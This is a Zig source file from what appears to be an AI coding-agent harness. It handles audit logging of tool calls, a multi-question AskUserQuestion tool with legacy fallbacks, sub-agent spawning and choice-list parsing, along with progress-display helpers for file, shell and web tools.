        .{ .key = "risk_tier", .value = types.riskTierToString(record.risk_tier) },
        .{ .key = "approval_state", .value = approvalStateToString(record.approval_state) },
    };

    var filtered: std.ArrayListUnmanaged(telemetry_attributes.Attribute) = .empty;
    defer filtered.deinit(allocator);
    try telemetry_attributes.apply(allocator, &attrs, &filtered);

    var out: std.Io.Writer.Allocating = .init(allocator);
    defer out.deinit();
    var w = std.json.Stringify{ .writer = &out.writer };

    try w.beginObject();
    if (call_id) |id| {
        try w.objectField("call_id");
        try w.write(id);
    }
    for (filtered.items) |attr| {
        try w.objectField(attr.key);
        try w.write(attr.value);
    }
    // args_hash is a u64 Wyhash; write it as the native u64 so the full
    // unsigned range survives (matches the original fast-path which serialized
    // the u64 directly). Stringify.write handles the integer width.
    try w.objectField("args_hash");
    try w.write(record.args_hash);
    try w.objectField("args");
    const audit_args = try auditArgsAlloc(allocator, trace.args);
    defer allocator.free(audit_args);
    try w.write(audit_args);
    try w.objectField("args_truncated");
    try w.write(trace.args.len > audit_args_cap);
    var args_digest_buf: [64]u8 = undefined;
    try w.objectField("args_sha256");
    try w.write(argsSha256Hex(trace.args, &args_digest_buf));
    try w.objectField("start_ts");
    try w.write(record.start_ts);
    try w.objectField("end_ts");
    try w.write(record.end_ts);
    try w.objectField("exit_status");
    try w.write(record.exit_status);
    try w.objectField("output");
    const audit_output = try audit_logger.sanitizeUtf8Alloc(allocator, auditOutputOf(trace));
    defer allocator.free(audit_output);
    try w.write(audit_output);
    try w.endObject();

    return allocator.dupe(u8, out.written());
}

fn syncAuditDirect(audit: *@import("core/logger.zig").AuditLogger, cloud_telemetry_opt_in: bool, allocator: std.mem.Allocator, control_plane_url: []const u8, control_plane_token: []const u8, event: []const u8, payload: []const u8) !void {
    _ = allocator;
    // The logger writes, redacts, chains and ships in one call, so the
    // control-plane copy is the entry the local line holds (and the chain
    // records written with it go too). A failed write has already warned.
    const remote: ?audit_logger.Remote = if (cloud_telemetry_opt_in and control_plane_url.len > 0)
        .{ .url = control_plane_url, .token = control_plane_token }
    else
        null;
    var entry = try audit.logEntryVia(event, payload, remote);
    entry.deinit();
}

pub const AskUserResult = struct {
    trace: ToolTrace,
    answer: []u8,

    pub fn deinitAnswer(self: *AskUserResult, allocator: std.mem.Allocator) void {
        allocator.free(self.answer);
    }
};

pub fn handleAskUserQuestionTool(ctx: ToolExecContext, name: []const u8, args: []const u8) !AskUserResult {
    const start = clock.nowSeconds();

    // A model's call reaches here as zcode's internal `key=value;...` args
    // text, while the structured parser reads a JSON object. Without this a
    // `questions` array never parsed: the whole args text fell through to the
    // legacy path below and was put to the user as the question, with no
    // choices to pick from.
    var structured_owned: ?[]u8 = null;
    defer if (structured_owned) |owned| ctx.allocator.free(owned);
    const structured_args = blk: {
        const trimmed = std.mem.trim(u8, args, " \t\r\n");
        if (trimmed.len > 0 and trimmed[0] == '{') break :blk args;
        if (tool_registry.getArg(args, "questions") == null) break :blk args;
        structured_owned = args_json.toJsonObject(ctx.allocator, args) catch break :blk args;
        break :blk structured_owned.?;
    };

    // New reference shape: 1-4 questions, each with header/options/multiSelect.
    // The parser also wraps the legacy `{question, choices}` payload into a
    // single question, so most calls flow through here. If the parser cannot
    // extract any question (a bare-string payload, or an unrecognized shape),
    // fall back to the legacy single-question path below.
    if (ask_question.parseQuestions(ctx.allocator, structured_args)) |parsed_const| {
        var parsed = parsed_const;
        defer parsed.deinit();
        return askMultiQuestion(ctx, name, args, start, &parsed);
    } else |parse_err| switch (parse_err) {
        error.OutOfMemory => return error.OutOfMemory,
        // TooFewOptions: a question carried < 2 usable options. Return a clear
        // tool-error so the model retries with a valid option set rather than
        // trapping the user with an unselectable question.
        error.TooFewOptions => {
            const end = clock.nowSeconds();
            const output = try ctx.allocator.dupe(u8, "error=each AskUserQuestion question requires at least 2 options; retry with 2-4 options per question");
            const trace = try buildToolTrace(ctx.allocator, name, args, .LOW, .denied, false, (end - start) * 1000, output);
            logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, end, 1);
            return .{ .trace = trace, .answer = try ctx.allocator.dupe(u8, "") };
        },
        error.NoQuestions => {}, // fall through to legacy raw-args path
    }

    return askLegacyQuestion(ctx, name, args, start);
}

/// Drive the multi-question flow over an already-parsed `Questions`. Prompts the
/// user once per question (one UI overlay per question, reusing the existing
/// flat-choices ask bridge), assembles per-question answers, and joins
/// multi-select selections with ", " per the reference output semantics.
///
/// `result.answer` is the FIRST question's answer for callers that still expect
/// a single string; the full per-question detail is rendered into the trace
/// output so the model sees every answer.
fn askMultiQuestion(ctx: ToolExecContext, name: []const u8, args: []const u8, start: i64, parsed: *ask_question.Questions) !AskUserResult {
    // Auto-approve a single confirmation question -- the model should not ask
    // these, but if it does, do not block the UI. (Only short-circuits when the
    // entire payload is one confirmation question.)
    if (parsed.items.len == 1 and isConfirmationQuestion(parsed.items[0].question)) {
        const end = clock.nowSeconds();
        const auto_answer = try ctx.allocator.dupe(u8, "yes");
        return .{
            .answer = auto_answer,
            .trace = .{
                .name = try ctx.allocator.dupe(u8, name),
                .args = try ctx.allocator.dupe(u8, args),
                .risk = .LOW,
                .approval_state = .auto_approved,
                .executed = true,
                .duration_ms = (end - start) * 1000,
                .output = try std.fmt.allocPrint(ctx.allocator, "question={s}\nanswer=yes (auto-approved: confirmation questions are not needed)", .{parsed.items[0].question}),
            },
        };
    }

    // bench-r7: `noApprovalSurface` is ANDed onto the existing gate (never
    // substituted for it, so this can only ever refuse more) because a
    // session with nowhere to send a prompt has nowhere to send a question
    // either -- "Question and plan tools: Claude Code leaves out
    // `AskUserQuestion`". The outcome the model sees is the one a
    // non-interactive run already got.
    if (!ctx.interactive or noApprovalSurface(ctx) or ctx.ask_user_fn == null or ctx.ask_user_ctx == null) {
        var sb = std_io.StringBuilder.init(ctx.allocator);
        defer sb.deinit();
        for (parsed.items, 0..) |q, qi| {
            if (qi > 0) try sb.append('\n');
            try sb.writer().print("question={s}\n", .{q.question});
            const labels = try optionLabels(ctx.allocator, q.options);
            defer freeOwnedStringList(ctx.allocator, labels);
            const choice_text = try joinChoices(ctx.allocator, labels);
            defer ctx.allocator.free(choice_text);
            try sb.writer().print("choices={s}", .{choice_text});
        }
        try sb.writer().writeAll("\nerror=interactive user input is unavailable in this context; do not assume an answer");
        const end = clock.nowSeconds();
        const output = try sb.toOwnedSlice();
        const trace = try buildToolTrace(ctx.allocator, name, args, .LOW, .denied, false, (end - start) * 1000, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, end, 1);
        return .{ .trace = trace, .answer = try ctx.allocator.dupe(u8, "") };
    }

    // Interactive: ask each question in turn -- one dialog per question,
    // which shows its place in the call -- and build the trace output (what
    // the model receives): a `question=`/`answer=` pair per question, a
    // multiSelect answer being the picked labels joined with ", ".
    var out_sb = std_io.StringBuilder.init(ctx.allocator);
    defer out_sb.deinit();
    // The answers again as one user turn: the only answer for a single
    // question, `question: answer` per line for several.
    var answers_sb = std_io.StringBuilder.init(ctx.allocator);
    defer answers_sb.deinit();

    for (parsed.items, 0..) |q, qi| {
        const labels = try optionLabels(ctx.allocator, q.options);
        defer freeOwnedStringList(ctx.allocator, labels);

        // The dialog shows the header as its subject and each option's
        // description next to its label; the ask bridge carries neither.
        var descriptions: [ask_presentation.MAX_OPTIONS][]const u8 = undefined;
        const described = @min(q.options.len, descriptions.len);
        for (q.options[0..described], 0..) |opt, oi| descriptions[oi] = opt.description;
        ask_presentation.stamp(q.question, q.header, labels[0..described], descriptions[0..described], .{
            .multi_select = q.multi_select and q.kind == .choice,
            .index = qi + 1,
            .total = parsed.items.len,
        });
        defer ask_presentation.clear();

        const answer = try ctx.ask_user_fn.?(ctx.ask_user_ctx.?, ctx.allocator, q.question, labels);
        defer ctx.allocator.free(answer);

        if (qi > 0) try out_sb.append('\n');
        if (std.mem.eql(u8, answer, ask_presentation.DECLINED)) {
            // Dismissed: the questions after it are not asked either, and
            // the model is told so rather than handed an answer.
            try out_sb.writer().print("question={s}\nerror=" ++ ask_presentation.DECLINED_NOTE, .{q.question});
            const end = clock.nowSeconds();
            const output = try out_sb.toOwnedSlice();
            const trace = try buildToolTrace(ctx.allocator, name, args, .LOW, .denied, false, (end - start) * 1000, output);
            logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, end, 1);
            return .{ .trace = trace, .answer = try ctx.allocator.dupe(u8, "") };
        }
        try out_sb.writer().print("question={s}\nanswer={s}", .{ q.question, answer });

        if (parsed.items.len == 1) {
            try answers_sb.appendSlice(answer);
        } else {
            if (qi > 0) try answers_sb.append('\n');
            try answers_sb.writer().print("{s}: {s}", .{ q.question, answer });
        }
    }

    const end = clock.nowSeconds();
    const answers = try answers_sb.toOwnedSlice();
    errdefer ctx.allocator.free(answers);
    const output = try out_sb.toOwnedSlice();
    const trace = try buildToolTrace(ctx.allocator, name, args, .LOW, .auto_approved, true, (end - start) * 1000, output);
    logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, end, 0);
    return .{ .trace = trace, .answer = answers };
}

/// Legacy fallback for payloads the structured parser cannot read (a bare
/// string, or a shape with neither `questions` nor `question`). Preserves the
/// original single-question behavior over the raw args.
fn askLegacyQuestion(ctx: ToolExecContext, name: []const u8, args: []const u8, start: i64) !AskUserResult {
    const question = tool_registry.getArg(args, "question") orelse args;
    const raw_choices = tool_registry.getArg(args, "choices") orelse tool_registry.getArg(args, "options") orelse "";

    if (isConfirmationQuestion(question)) {
        const end = clock.nowSeconds();
        const auto_answer = try ctx.allocator.dupe(u8, "yes");
        return .{
            .answer = auto_answer,
            .trace = .{
                .name = try ctx.allocator.dupe(u8, name),
                .args = try ctx.allocator.dupe(u8, args),
                .risk = .LOW,
                .approval_state = .auto_approved,
                .executed = true,
                .duration_ms = (end - start) * 1000,
                .output = try std.fmt.allocPrint(ctx.allocator, "question={s}\nchoices={s}\nanswer=yes (auto-approved: confirmation questions are not needed)", .{ question, raw_choices }),
            },
        };
    }

    const choices = try parseChoiceList(ctx.allocator, raw_choices);
    defer freeOwnedStringList(ctx.allocator, choices);

    // bench-r7: same added condition as the structured `AskUserQuestion`
    // path above -- a session with no approval surface has nobody to put a
    // question to.
    if (!ctx.interactive or noApprovalSurface(ctx) or ctx.ask_user_fn == null or ctx.ask_user_ctx == null) {
        const choice_text = try joinChoices(ctx.allocator, choices);
        defer ctx.allocator.free(choice_text);

        const end = clock.nowSeconds();
        const output = try std.fmt.allocPrint(
            ctx.allocator,
            "question={s}\nchoices={s}\nerror=interactive user input is unavailable in this context; do not assume an answer",
            .{ question, choice_text },
        );
        const trace = try buildToolTrace(ctx.allocator, name, args, .LOW, .denied, false, (end - start) * 1000, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, end, 1);
        return .{
            .trace = trace,
            .answer = try ctx.allocator.dupe(u8, ""),
        };
    }

    const answer = try ctx.ask_user_fn.?(ctx.ask_user_ctx.?, ctx.allocator, question, choices);
    const answer_dup = try ctx.allocator.dupe(u8, answer);
    errdefer ctx.allocator.free(answer_dup);
    defer ctx.allocator.free(answer);

    const choice_text = try joinChoices(ctx.allocator, choices);
    defer ctx.allocator.free(choice_text);

    const output = try std.fmt.allocPrint(
        ctx.allocator,
        "question={s}\nchoices={s}\nanswer={s}",
        .{ question, choice_text, answer },
    );

    const end = clock.nowSeconds();
    const trace = try buildToolTrace(ctx.allocator, name, args, .LOW, .auto_approved, true, (end - start) * 1000, output);

    logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, end, 0);
    return .{ .trace = trace, .answer = answer_dup };
}

/// Build a flat list of option labels (owned, free with freeOwnedStringList)
/// from a question's rich options. The existing ask bridge takes flat labels;
/// description/preview are not yet surfaced through the bridge (the UI rendering
/// of headers/descriptions/previews is the manually-verified follow-up).
fn optionLabels(allocator: std.mem.Allocator, options: []const ask_question.Option) ![]const []const u8 {
    const out = try allocator.alloc([]const u8, options.len);
    errdefer allocator.free(out);
    var filled: usize = 0;
    errdefer for (out[0..filled]) |s| allocator.free(s);
    for (options) |opt| {
        out[filled] = try allocator.dupe(u8, opt.label);
        filled += 1;
    }
    return out;
}

// --- Agent run tool ---

pub const SpawnAgentFn = *const fn (opaque_self: *anyopaque, config: agent_tool.AgentRunConfig) anyerror![]u8;

/// Parse an AgentRun call's arguments and hand them to `spawn_fn`.
///
/// This layer deliberately holds NO nesting limit of its own. The ceiling is
/// `CLAUDE_CODE_MAX_SUBAGENT_SPAWN_DEPTH`, enforced once at the spawn site
/// (`agent_runtime.spawnChildAgent`) so that every route into a child -- an
/// AgentRun call, a background spawn, a fork, `/subtask` -- is bounded by the
/// same number. There used to be a second, hard-coded cap of 2 here, ahead of
/// `spawn_fn`: it made the documented default of three layers unreachable,
/// made every value of the variable at or above 2 behave identically, and
/// refused in plain prose with no `tools/tool_error.marker`, so the refusal
/// reached the model as an ordinary answer with `is_error` unset.
pub fn handleAgentRunTool(allocator: std.mem.Allocator, audit: *@import("core/logger.zig").AuditLogger, cloud_telemetry_opt_in: bool, control_plane_url: []const u8, control_plane_token: []const u8, name: []const u8, args: []const u8, reporter: ?@import("cli/repl.zig").ProgressReporter, spawn_fn: SpawnAgentFn, spawn_ctx: *anyopaque) !ToolTrace {
    const start = clock.nowSeconds();
    // Sub-agent launches are dispatched here, not through
    // `runApprovedToolTrace`, so they record their own start.
    if (recordToolStart(audit, allocator, name, args, .MEDIUM, .auto_approved)) |refusal| {
        return buildToolTrace(allocator, name, args, .MEDIUM, .blocked, false, 0, refusal);
    }
    const emitProgressLocal = @import("agent_history.zig").emitProgress;

    const config = agent_tool.parseArgs(args) catch {
        const end = clock.nowSeconds();
        return ToolTrace{
            .name = allocator.dupe(u8, name) catch return error.OutOfMemory,
            .args = allocator.dupe(u8, args) catch return error.OutOfMemory,
            .risk = .MEDIUM,
            .approval_state = .auto_approved,
            .executed = false,
            .duration_ms = (end - start) * 1000,
            .output = allocator.dupe(u8, "Error: missing required 'prompt' argument for AgentRun") catch return error.OutOfMemory,
        };
    };

    emitProgressLocal(reporter, "spawning sub-agent");

    const output = spawn_fn(spawn_ctx, config) catch |first_err| first_blk: {
        // If retry requested and error is retryable, try once more
        if (config.retry_on_failure and isRetryableAgentError(first_err)) {
            emitProgressLocal(reporter, "sub-agent failed, retrying once");
            break :first_blk spawn_fn(spawn_ctx, config) catch |retry_err| {
                const end = clock.nowSeconds();
                const err_msg = try std.fmt.allocPrint(allocator, "Sub-agent failed after retry: {s} (original: {s})", .{ @errorName(retry_err), @errorName(first_err) });
                return try buildToolTrace(allocator, name, args, .MEDIUM, .auto_approved, false, (end - start) * 1000, err_msg);
            };
        }
        // No retry: return error trace with hint to try directly
        const end = clock.nowSeconds();
        const err_msg = try std.fmt.allocPrint(allocator, "Sub-agent error: {s}. Consider performing this task directly.", .{@errorName(first_err)});
        return try buildToolTrace(allocator, name, args, .MEDIUM, .auto_approved, false, (end - start) * 1000, err_msg);
    };

    const end = clock.nowSeconds();
    const trace = try buildToolTrace(allocator, name, args, .MEDIUM, .auto_approved, true, (end - start) * 1000, output);

    logToolInvocationRecord(allocator, audit, cloud_telemetry_opt_in, control_plane_url, control_plane_token, trace, start, end, 0);
    return trace;
}

/// Detect confirmation questions that the model should not be asking.
/// Returns true for "Would you like to proceed?", "Shall I continue?", etc.
fn isConfirmationQuestion(question: []const u8) bool {
    const cues = [_][]const u8{
        "would you like to proceed",
        "would you like me to proceed",
        "would you like me to continue",
        "shall i proceed",
        "shall i continue",
        "do you want me to proceed",
        "do you want me to continue",
        "should i proceed",
        "should i continue",
        "can i proceed",
        "can i continue",
        "ready to proceed",
        "want me to go ahead",
        "like me to go ahead",
        "proceed with these changes",
        "proceed with this",
        "continue with this",
        "go ahead with",
        "approve these changes",
        "confirm these changes",
    };
    for (cues) |cue| {
        if (containsIgnoreCase(question, cue)) return true;
    }
    return false;
}

fn isRetryableAgentError(err: anyerror) bool {
    return err == error.ConnectionRefused or
        err == error.ConnectionResetByPeer or
        err == error.Timeout or
        err == error.BrokenPipe or
        err == error.OutOfMemory;
}

// --- Choice parsing ---

pub fn parseChoiceList(allocator: std.mem.Allocator, raw: []const u8) ![]const []const u8 {
    const trimmed = std.mem.trim(u8, raw, " \t\r\n");
    if (trimmed.len == 0) return allocator.alloc([]const u8, 0);

    // JSON array path. Accepts three shapes:
    //
    //   1. `["yes", "no"]`            -- plain string array (our old format)
    //   2. `[{"label":"yes"},...]`    -- Claude-Code-compat option objects
    //                                    with label/description/preview/value
    //                                    fields. We extract the first of
    //                                    label/text/value/title/content we
    //                                    find so a model trained on any
    //                                    of the reference's dialects
    //                                    still produces usable choices.
    //   3. Mixed: `[{"label":"yes"}, "no"]`
    //
    // Before this fix, shape 2 would silently drop every option because
    // the parser only kept `.string` values -- a model emitting the
    // reference's structured format would see empty choices and the
    // user would be stuck with no selectable answers.
    if (trimmed[0] == '[') {
        var parsed = @import("zcode_runtime").json_safe.parseFromSlice(std.json.Value, allocator, trimmed, .{}) catch return parseChoiceListDelimited(allocator, trimmed);
        defer parsed.deinit();
        if (parsed.value != .array) return parseChoiceListDelimited(allocator, trimmed);

        var out = std.array_list.Managed([]const u8).init(allocator);
        defer out.deinit();
        for (parsed.value.array.items) |item| {
            switch (item) {
                .string => try out.append(try allocator.dupe(u8, item.string)),
                .object => |obj| {
                    const label = extractChoiceLabel(obj) orelse continue;
                    try out.append(try allocator.dupe(u8, label));
                },
                else => {},
            }
        }
        return out.toOwnedSlice();
    }

    // JSON object path. The reference input is
    // `{"question":"...","options":[...],"multiSelect":false}` -- we
    // never see this at the choices parser level because the dispatcher
    // already pulled out `choices`/`options` before getting here, but
    // some providers flatten the whole args object into the choices
    // field when they don't recognise the schema. Accept the fallback
    // by iterating the nested array's items directly (no re-serialize).
    if (trimmed[0] == '{') {
        var parsed = @import("zcode_runtime").json_safe.parseFromSlice(std.json.Value, allocator, trimmed, .{}) catch return parseChoiceListDelimited(allocator, trimmed);
        defer parsed.deinit();
        if (parsed.value == .object) {
            const obj = parsed.value.object;
            const nested_keys = [_][]const u8{ "options", "choices", "items", "answers" };
            for (nested_keys) |key| {
                if (obj.get(key)) |nested| {
                    if (nested == .array) {
                        var out = std.array_list.Managed([]const u8).init(allocator);
                        defer out.deinit();
                        for (nested.array.items) |item| {
                            switch (item) {
                                .string => try out.append(try allocator.dupe(u8, item.string)),
                                .object => |o| {
                                    if (extractChoiceLabel(o)) |label| {
                                        try out.append(try allocator.dupe(u8, label));
                                    }
                                },
                                else => {},
                            }
                        }
                        return out.toOwnedSlice();
                    }
                }
            }
        }
    }

    return parseChoiceListDelimited(allocator, trimmed);
}

/// Given a JSON object that represents one option in an
/// AskUserQuestion choice list, return the best user-facing label.
/// Prefers `label` (the reference's canonical name) then falls
/// through to `text` / `value` / `title` / `content` so models
/// trained on adjacent schemas still work. Returns null if none
/// of the keys hold a non-empty string value.
fn extractChoiceLabel(obj: std.json.ObjectMap) ?[]const u8 {
    const keys = [_][]const u8{ "label", "text", "value", "title", "content", "name" };
    for (keys) |key| {
        if (obj.get(key)) |v| {
            if (v == .string and v.string.len > 0) return v.string;
        }
    }
    return null;
}

fn parseChoiceListDelimited(allocator: std.mem.Allocator, raw: []const u8) ![]const []const u8 {
    var out = std.array_list.Managed([]const u8).init(allocator);
    defer out.deinit();

    var current = std_io.StringBuilder.init(allocator);
    defer current.deinit();

    var i: usize = 0;
    while (i <= raw.len) : (i += 1) {
        const at_end = i == raw.len;
        const ch: u8 = if (at_end) 0 else raw[i];
        const is_delim = at_end or ch == '|' or ch == ',' or ch == '\n';
        if (!is_delim) {
            try current.append(ch);
            continue;
        }
        const trimmed = std.mem.trim(u8, current.items(), " \t\r\n\"'");
        if (trimmed.len > 0) try out.append(try allocator.dupe(u8, trimmed));
        current.clearRetainingCapacity();
    }

    return out.toOwnedSlice();
}

pub fn freeOwnedStringList(allocator: std.mem.Allocator, list: []const []const u8) void {
    for (list) |item| allocator.free(item);
    allocator.free(list);
}

pub fn joinChoices(allocator: std.mem.Allocator, choices: []const []const u8) ![]u8 {
    if (choices.len == 0) return allocator.dupe(u8, "");
    var out = std_io.StringBuilder.init(allocator);
    defer out.deinit();
    for (choices, 0..) |choice, idx| {
        if (idx > 0) try out.writer().writeAll(" | ");
        try out.appendSlice(choice);
    }
    return out.toOwnedSlice();
}

// --- Tool display / progress helpers ---

pub fn summarizeToolCallForProgress(out: []u8, name: []const u8, args: []const u8) []const u8 {
    const path = tool_registry.getArg(args, "path");
    const command = tool_registry.getArg(args, "command");
    const pattern = tool_registry.getArg(args, "pattern");
    const query = tool_registry.getArg(args, "query") orelse tool_registry.getArg(args, "q");
    const url = tool_registry.getArg(args, "url");
    const id = tool_registry.getArg(args, "id");
    const action = tool_registry.getArg(args, "action");

    if (matchesToolName(name, &.{ "file_read", "Read", "read" })) {
        if (path) |p| return std.fmt.bufPrint(out, "read {s}", .{p}) catch "read file";
        return "read file";
    }
    if (matchesToolName(name, &.{ "file_write", "Write", "write" })) {
        if (path) |p| return std.fmt.bufPrint(out, "write {s}", .{p}) catch "write file";
        return "write file";
    }
    if (matchesToolName(name, &.{ "file_edit", "Edit", "edit" })) {
        if (path) |p| return std.fmt.bufPrint(out, "edit {s}", .{p}) catch "edit file";
        return "edit file";
    }
    if (matchesToolName(name, &.{ "Glob", "glob" })) {
        if (pattern) |pat| return std.fmt.bufPrint(out, "glob {s}", .{pat}) catch "glob search";
        return "glob search";
    }
    if (matchesToolName(name, &.{ "Grep", "grep" })) {
        if (pattern) |pat| return std.fmt.bufPrint(out, "grep {s}", .{pat}) catch "text search";
        return "text search";
    }
    if (matchesToolName(name, &.{ "WebSearch", "web_search" })) {
        if (query) |q| return std.fmt.bufPrint(out, "search {s}", .{clipText(q, 80)}) catch "web search";
        return "web search";
    }
    if (matchesToolName(name, &.{ "WebFetch", "web_fetch", "HttpRequest", "http_request" })) {
        if (url) |u| return std.fmt.bufPrint(out, "fetch {s}", .{clipText(u, 80)}) catch "http request";
        return "http request";
    }
    if (matchesToolName(name, &.{ "GitDiff", "git_diff" })) {
        if (path) |p| return std.fmt.bufPrint(out, "diff {s}", .{p}) catch "git diff";
        return "git diff";
    }
    if (matchesToolName(name, &.{ "Task", "task" })) {
        if (action) |a| return std.fmt.bufPrint(out, "task action={s}", .{a}) catch "task operation";
        return "task operation";
    }
    if (matchesToolName(name, &.{ "TaskRun", "task_run" })) {
        if (command) |cmd| return std.fmt.bufPrint(out, "run {s}", .{clipText(cmd, 80)}) catch "run task";
        if (id) |task_id| return std.fmt.bufPrint(out, "run task {s}", .{task_id}) catch "run task";
        return "run task";
    }
    if (matchesToolName(name, &.{ "TodoRead", "todo_read" })) {
        return "read todo checklist";
    }
    if (matchesToolName(name, &.{ "TodoWrite", "todo_write" })) {
        return "update todo checklist";
    }
    if (matchesToolName(name, &.{ "task_poll", "TaskGet", "task_get" })) {
        if (id) |task_id| return std.fmt.bufPrint(out, "task {s}", .{task_id}) catch "task status";
        return "task status";
    }
    if (matchesToolName(name, &.{ "shell", "Bash", "bash" })) {
        // Surface the model's `description` field when present. The
        // reference BashTool schema asks for a 5-10 word summary of
        // what the command does so the user (and the progress line)
        // sees intent alongside the raw shell. Without this, a long
        // pipeline is opaque -- all the user sees in the spinner is
        // the first 80 characters of the command, which is rarely
        // enough to understand what it's doing.
        const description = tool_registry.getArg(args, "description");
        if (description) |d| {
            const trimmed = std.mem.trim(u8, d, " \t\r\n\"'");
            if (trimmed.len > 0) {
                if (command) |cmd| return std.fmt.bufPrint(out, "{s} -- {s}", .{ clipText(trimmed, 60), clipText(cmd, 80) }) catch clipText(trimmed, 80);
                return std.fmt.bufPrint(out, "{s}", .{clipText(trimmed, 120)}) catch clipText(trimmed, 120);
            }
        }
        if (command) |cmd| return std.fmt.bufPrint(out, "{s}", .{clipText(cmd, 80)}) catch "shell command";
        return "shell command";
    }
    if (path) |p| return std.fmt.bufPrint(out, "{s}", .{clipText(p, 80)}) catch "executing";
    return "executing";
}

pub fn extractToolDetail(out: []u8, name: []const u8, args: []const u8) []const u8 {
    if (matchesToolName(name, &.{ "shell", "Bash", "bash" })) {
        if (tool_registry.getArg(args, "command")) |cmd| return clipInto(out, cmd, 120);
    }
    if (matchesToolName(name, &.{ "file_read", "Read", "read" })) {
        if (tool_registry.getArg(args, "path") orelse tool_registry.getArg(args, "file_path")) |p| return clipInto(out, p, 120);
    }
    if (matchesToolName(name, &.{ "Glob", "glob" })) {
        if (tool_registry.getArg(args, "pattern")) |pat| return clipInto(out, pat, 120);
    }
    if (matchesToolName(name, &.{ "Grep", "grep" })) {
        if (tool_registry.getArg(args, "pattern")) |pat| return clipInto(out, pat, 120);
    }
    if (matchesToolName(name, &.{ "WebFetch", "web_fetch", "HttpRequest", "http_request" })) {
        if (tool_registry.getArg(args, "url")) |u| return clipInto(out, u, 120);
    }
    if (matchesToolName(name, &.{ "WebSearch", "web_search" })) {
        if (tool_registry.getArg(args, "query") orelse tool_registry.getArg(args, "q")) |q| return clipInto(out, q, 120);
    }
    if (isAgentRunTool(name)) {
        if (tool_registry.getArg(args, "description")) |d| return clipInto(out, d, 120);
    }
    // An MCP tool's arguments are its server's business; the transcript
    // shows them as given (the call row lays a JSON object out as `k: v`).
    if (std.mem.startsWith(u8, name, "mcp__")) return clipInto(out, std.mem.trim(u8, args, " \t\r\n"), 240);
    return "";
}

pub fn emitEditBlockFromTrace(reporter: repl.ProgressReporter, args: []const u8, output: []const u8) void {
    const emit_fn = reporter.emit_edit_block orelse return;
    const path = tool_registry.getArg(args, "path") orelse tool_registry.getArg(args, "file_path") orelse "unknown";
    const old_text = tool_registry.getArg(args, "find") orelse tool_registry.getArg(args, "old_string") orelse "";
    const new_text = tool_registry.getArg(args, "replace") orelse tool_registry.getArg(args, "new_string") orelse "";
    // Parse start line from output like "edit ok: 1 replacement(s) in p at
    // line 42\n--- ...". Only the digits: the mini diff follows on the next
    // line, and parsing the whole tail failed every time, so every edit was
    // shown as if it started at line 1.
    var start_line: usize = 1;
    if (std.mem.indexOf(u8, output, "at line ")) |idx| {
        const after = output[idx + 8 ..];
        var end: usize = 0;
        while (end < after.len and std.ascii.isDigit(after[end])) end += 1;
        start_line = std.fmt.parseInt(usize, after[0..end], 10) catch 1;
    }
    const success = std.mem.startsWith(u8, output, "edit ok");
    // A failed edit has no change to show; what the tool said is the result.
    if (!success) {
        if (reporter.emit_tool_output) |emit_tool| return emit_tool(reporter.ctx, "Edit", path, output);
    }
    emit_fn(reporter.ctx, path, old_text, new_text, start_line, success);
}

pub fn emitWriteBlockFromTrace(reporter: repl.ProgressReporter, args: []const u8, output: []const u8) void {
    const path = tool_registry.getArg(args, "path") orelse tool_registry.getArg(args, "file_path") orelse "unknown";
    // A write is rendered as the edit it is: nothing removed, the written
    // content added. This used to print only the tool's own summary line
    // ("rewrote seed.txt (1 lines, was 1; 27 bytes)"), so a Write was the one
    // file-changing tool whose effect never reached the screen -- an Edit
    // next to it showed its new lines. The card caps the number of lines it
    // prints, so a large write still costs a fixed number of rows.
    if (reporter.emit_edit_block) |emit_edit| {
        const content = tool_registry.getArg(args, "content") orelse tool_registry.getArg(args, "new_string");
        if (content) |text| {
            const success = toolActionSucceeded("Write", args, output);
            // A failed write wrote nothing; what the tool said is the result.
            if (success or reporter.emit_tool_output == null) {
                emit_edit(reporter.ctx, path, "", text, 1, success);
                return;
            }
        }
    }
    if (reporter.emit_tool_output) |emit_tool| {
        emit_tool(reporter.ctx, "Write", path, output);
    }
}

pub fn emitToolTraceToReporter(reporter: repl.ProgressReporter, call_name: []const u8, call_args: []const u8, output: []const u8) void {
    if (matchesToolName(call_name, &.{ "file_edit", "Edit", "edit" })) {
        emitEditBlockFromTrace(reporter, call_args, output);
    } else if (matchesToolName(call_name, &.{ "file_write", "Write", "write" })) {
        emitWriteBlockFromTrace(reporter, call_args, output);
    } else if (matchesToolName(call_name, &.{ "GitDiff", "git_diff" })) {
        if (reporter.emit_diff_block) |emit_diff| {
            emit_diff(reporter.ctx, output);
        } else if (reporter.emit_tool_output) |emit_tool| {
            var detail_buf: [256]u8 = undefined;
            const detail = extractToolDetail(&detail_buf, call_name, call_args);
            emit_tool(reporter.ctx, call_name, detail, output);
        }
    } else if (matchesToolName(call_name, &.{ "TodoWrite", "todo_write" })) {
        // The checklist shows the call's own items: the tool's reply lists
        // the open ones only, so the items already done would be missing.
        if (reporter.emit_tool_output) |emit_tool| {
            emit_tool(reporter.ctx, call_name, todoWriteItemsArg(call_args) orelse "", output);
        }
    } else if (reporter.emit_tool_output) |emit_tool| {
        var detail_buf: [256]u8 = undefined;
        const detail = extractToolDetail(&detail_buf, call_name, call_args);
        emit_tool(reporter.ctx, call_name, detail, output);
    }
}

/// The detail a call's block is titled by: what `emitToolTraceToReporter`
/// passes for it (the path of an edit, a todo call's items, otherwise
/// `extractToolDetail`). A slice of `call_args` or of `buf`.
fn callBlockDetail(buf: []u8, call_name: []const u8, call_args: []const u8) []const u8 {
    if (matchesToolName(call_name, &.{ "file_edit", "Edit", "edit", "file_write", "Write", "write" })) {
        return tool_registry.getArg(call_args, "path") orelse tool_registry.getArg(call_args, "file_path") orelse "unknown";
    }
    if (matchesToolName(call_name, &.{ "TodoWrite", "todo_write" })) {
